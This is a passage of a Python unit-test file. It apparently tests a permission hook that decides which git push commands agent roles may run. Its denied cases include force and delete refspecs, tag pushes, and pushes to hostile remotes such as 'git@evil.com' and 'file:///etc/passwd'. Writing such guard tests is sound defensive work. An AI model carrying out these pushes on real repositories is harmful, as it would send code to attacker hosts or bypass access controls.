            "git push torin/feat",
        ):
            with self.subTest(cmd=cmd):
                res = self._eval(cmd, role="alpha", record=self._record())
                self.assertNotEqual(res["tier"], 1, res.get("reason"))
                self.assertGreaterEqual(res["tier"], 2)

    def test_delete_and_force_refspecs_are_denied(self):
        for cmd in (
            "git push origin :torin/feat",
            "git push origin +torin/feat",
            "git push origin +HEAD:refs/heads/torin/feat",
        ):
            with self.subTest(cmd=cmd):
                res = self._eval(cmd, role="alpha", record=self._record())
                self.assertNotEqual(res["tier"], 1, res.get("reason"))
                self.assertGreaterEqual(res["tier"], 2)

    def test_unsafe_remote_names_are_denied(self):
        for cmd in (
            "git push https://github.com/x/y.git torin/feat",
            "git push file:///etc/passwd torin/feat",
            "git push ../evil.git torin/feat",
            "git push git@evil.com:x/y.git torin/feat",
        ):
            with self.subTest(cmd=cmd):
                res = self._eval(cmd, role="alpha", record=self._record())
                self.assertNotEqual(res["tier"], 1, res.get("reason"))
                self.assertGreaterEqual(res["tier"], 2)

    def test_tag_refspec_is_denied(self):
        for cmd in (
            "git push origin refs/tags/v1",
            "git push origin torin/feat:refs/tags/v1",
        ):
            with self.subTest(cmd=cmd):
                res = self._eval(cmd, role="alpha", record=self._record())
                self.assertNotEqual(res["tier"], 1, res.get("reason"))
                self.assertGreaterEqual(res["tier"], 2)

    def test_pup_push_stays_read_only(self):
        for cmd in (
            "git push -u origin torin/feat",
            "git push origin torin/feat",
            "git push",
        ):
            with self.subTest(cmd=cmd):
                res = self._eval(cmd, role="pup", record=self._record())
                self.assertNotEqual(res["tier"], 1, res.get("reason"))
                self.assertGreaterEqual(res["tier"], 2)

    def test_safe_push_hook_end_to_end(self):
        self._write_project_file("wp4y057-proj", self._record())
        dec, reason, row = self._hook_bash(
            "git push -u origin torin/wp-4y0-57-feat", role="alpha", pid="wp4y057-proj"
        )
        self.assertEqual(dec, "allow", reason)
        dec, reason, row = self._hook_bash(
            "git push origin main", role="alpha", pid="wp4y057-proj"
        )
        self.assertEqual(dec, "deny", reason)


if __name__ == "__main__":
    unittest.main()